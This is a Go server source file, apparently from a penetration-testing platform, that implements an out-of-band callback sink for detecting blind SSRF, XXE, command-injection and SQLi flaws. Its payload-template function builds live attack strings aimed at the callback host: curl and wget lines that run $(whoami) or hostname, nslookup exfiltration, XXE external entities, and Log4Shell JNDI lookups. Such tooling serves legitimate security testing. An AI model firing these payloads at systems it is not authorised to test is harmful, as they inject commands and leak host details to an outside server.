package server

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"sort"
	"strings"
	"sync"
	"time"
)

// #6 OOB（带外交互）监测。给盲打场景（SSRF / 盲 XXE / 盲命令注入 / 盲 SQLi）提供一个
// 关联令牌：测试者把令牌拼进 payload（DNS / HTTP 回连），目标一旦触发，回连会命中
// 本服务的公开摄取端点 /api/public/oob/{token}，被记录成一条交互。前端轮询 token 的
// 交互列表即可确认漏洞是否“响了”。
//
// 真正的 DNS 带外需要一个权威 DNS 服务器，这超出本进程范围；这里实现 HTTP(S) 带外
// 全链路（注册令牌 → 公开摄取 → 轮询），DNS 部分给出可直接使用的 payload 模板，实际
// 捕获依赖外部 DNS 回连转发到本摄取端点。

type oobInteraction struct {
	ID       string            `json:"id"`
	Token    string            `json:"token"`
	At       int64             `json:"at"` // unix ms
	Proto    string            `json:"proto"`
	Method   string            `json:"method"`
	Path     string            `json:"path"`
	RemoteIP string            `json:"remote_ip"`
	UA       string            `json:"ua,omitempty"`
	Query    string            `json:"query,omitempty"`
	Headers  map[string]string `json:"headers,omitempty"`
	Body     string            `json:"body,omitempty"`
}

type oobToken struct {
	Token        string           `json:"token"`
	CreatedAt    int64            `json:"created_at"`
	Note         string           `json:"note,omitempty"`
	Interactions []oobInteraction `json:"interactions"`
}

type oobStore struct {
	mu     sync.Mutex
	tokens map[string]*oobToken
}

const oobMaxInteractions = 200

func newOOBStore() *oobStore { return &oobStore{tokens: map[string]*oobToken{}} }

func (o *oobStore) register(note string) *oobToken {
	o.mu.Lock()
	defer o.mu.Unlock()
	var b [8]byte
	_, _ = rand.Read(b[:])
	tok := hex.EncodeToString(b[:])
	t := &oobToken{Token: tok, CreatedAt: time.Now().UnixMilli(), Note: strings.TrimSpace(note), Interactions: []oobInteraction{}}
	o.tokens[tok] = t
	return t
}

func (o *oobStore) get(token string) (*oobToken, bool) {
	o.mu.Lock()
	defer o.mu.Unlock()
	t, ok := o.tokens[token]
	if !ok {
		return nil, false
	}
	cp := *t
	cp.Interactions = append([]oobInteraction(nil), t.Interactions...)
	return &cp, true
}

func (o *oobStore) list() []*oobToken {
	o.mu.Lock()
	defer o.mu.Unlock()
	out := make([]*oobToken, 0, len(o.tokens))
	for _, t := range o.tokens {
		cp := *t
		cp.Interactions = append([]oobInteraction(nil), t.Interactions...)
		out = append(out, &cp)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].CreatedAt > out[j].CreatedAt })
	return out
}

func (o *oobStore) record(token string, it oobInteraction) bool {
	o.mu.Lock()
	defer o.mu.Unlock()
	t, ok := o.tokens[token]
	if !ok {
		return false
	}
	t.Interactions = append(t.Interactions, it)
	if len(t.Interactions) > oobMaxInteractions {
		t.Interactions = t.Interactions[len(t.Interactions)-oobMaxInteractions:]
	}
	return true
}

func (o *oobStore) revoke(token string) {
	o.mu.Lock()
	defer o.mu.Unlock()
	delete(o.tokens, token)
}

// --- HTTP handlers ---

func (s *Server) oobRegister(w http.ResponseWriter, r *http.Request) {
	var req struct {
		Note string `json:"note"`
	}
	_ = json.NewDecoder(r.Body).Decode(&req)
	t := s.oob.register(req.Note)
	writeJSON(w, 200, s.oobTokenView(r, t))
}

func (s *Server) oobList(w http.ResponseWriter, r *http.Request) {
	rows := s.oob.list()
	views := make([]map[string]any, 0, len(rows))
	for _, t := range rows {
		views = append(views, s.oobTokenView(r, t))
	}
	writeJSON(w, 200, map[string]any{"tokens": views})
}

func (s *Server) oobGet(w http.ResponseWriter, r *http.Request) {
	tok := r.PathValue("token")
	t, ok := s.oob.get(tok)
	if !ok {
		writeErr(w, 404, "未知令牌")
		return
	}
	writeJSON(w, 200, s.oobTokenView(r, t))
}

func (s *Server) oobRevoke(w http.ResponseWriter, r *http.Request) {
	s.oob.revoke(r.PathValue("token"))
	writeJSON(w, 200, map[string]any{"ok": true})
}

// oobIngest is the PUBLIC callback sink (no JWT). Any method hitting
// /api/public/oob/{token}[/...] records an interaction.
func (s *Server) oobIngest(w http.ResponseWriter, r *http.Request) {
	tok := r.PathValue("token")
	headers := map[string]string{}
	for k := range r.Header {
		headers[k] = r.Header.Get(k)
	}
	var body string
	if r.Body != nil {
		buf := make([]byte, 2048)
		n, _ := r.Body.Read(buf)
		body = string(buf[:n])
	}
	it := oobInteraction{
		ID:       randHex(6),
		Token:    tok,
		At:       time.Now().UnixMilli(),
		Proto:    "http",
		Method:   r.Method,
		Path:     r.URL.Path,
		RemoteIP: oobClientIP(r),
		UA:       r.UserAgent(),
		Query:    r.URL.RawQuery,
		Headers:  headers,
		Body:     body,
	}
	if !s.oob.record(tok, it) {
		writeErr(w, 404, "未知令牌")
		return
	}
	// 回连方通常不读响应；返回 1x1 像素般的最小体即可。
	w.Header().Set("Content-Type", "text/plain")
	w.WriteHeader(200)
	_, _ = w.Write([]byte("ok"))
}

func (s *Server) oobTokenView(r *http.Request, t *oobToken) map[string]any {
	host := oobCallbackHost(r)
	base := "http://" + host + "/api/public/oob/" + t.Token
	payloads := map[string]string{
		"http_ssrf":     base,
		"curl":          "curl " + base + "/$(whoami)",
		"wget_dns":      "wget http://" + host + "/api/public/oob/" + t.Token + "/`hostname`",
		"xxe":           `<!ENTITY % x SYSTEM "` + base + `/xxe"> %x;`,
		"log4shell_url": "${jndi:ldap://" + host + "/" + t.Token + "}",
	}
	// DNS 带外 payload：仅在配置了区域后出现，<token>.<zone> 可直接拼进盲回连。
	dnsDomain := ""
	if cfg := s.loadOOBDNSConfig(); cfg.Zone != "" {
		dnsDomain = t.Token + "." + cfg.Zone
		payloads["dns_domain"] = dnsDomain
		payloads["dns_curl"] = "curl http://" + dnsDomain + "/"
		payloads["dns_nslookup"] = "nslookup $(whoami)." + dnsDomain
		payloads["log4shell_dns"] = "${jndi:dns://" + dnsDomain + "}"
		payloads["xxe_dns"] = `<!ENTITY % x SYSTEM "http://` + dnsDomain + `/x"> %x;`
	}
	return map[string]any{
		"token":        t.Token,
		"created_at":   t.CreatedAt,
		"note":         t.Note,
		"interactions": t.Interactions,
		"http_url":     base,
		"dns_domain":   dnsDomain,
		"payloads":     payloads,
	}
}

func oobCallbackHost(r *http.Request) string {
	if h := strings.TrimSpace(firstNonEmpty(r.Header.Get("X-Forwarded-Host"), r.Host)); h != "" {
		return h
	}
	return "YOUR_HOST"
}

func firstNonEmpty(vals ...string) string {
	for _, v := range vals {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func oobClientIP(r *http.Request) string {
	if xff := r.Header.Get("X-Forwarded-For"); xff != "" {
		if i := strings.IndexByte(xff, ','); i > 0 {
			return strings.TrimSpace(xff[:i])
		}
		return strings.TrimSpace(xff)
	}
	host := r.RemoteAddr
	if i := strings.LastIndexByte(host, ':'); i > 0 {
		host = host[:i]
	}
	return host
}

func randHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}
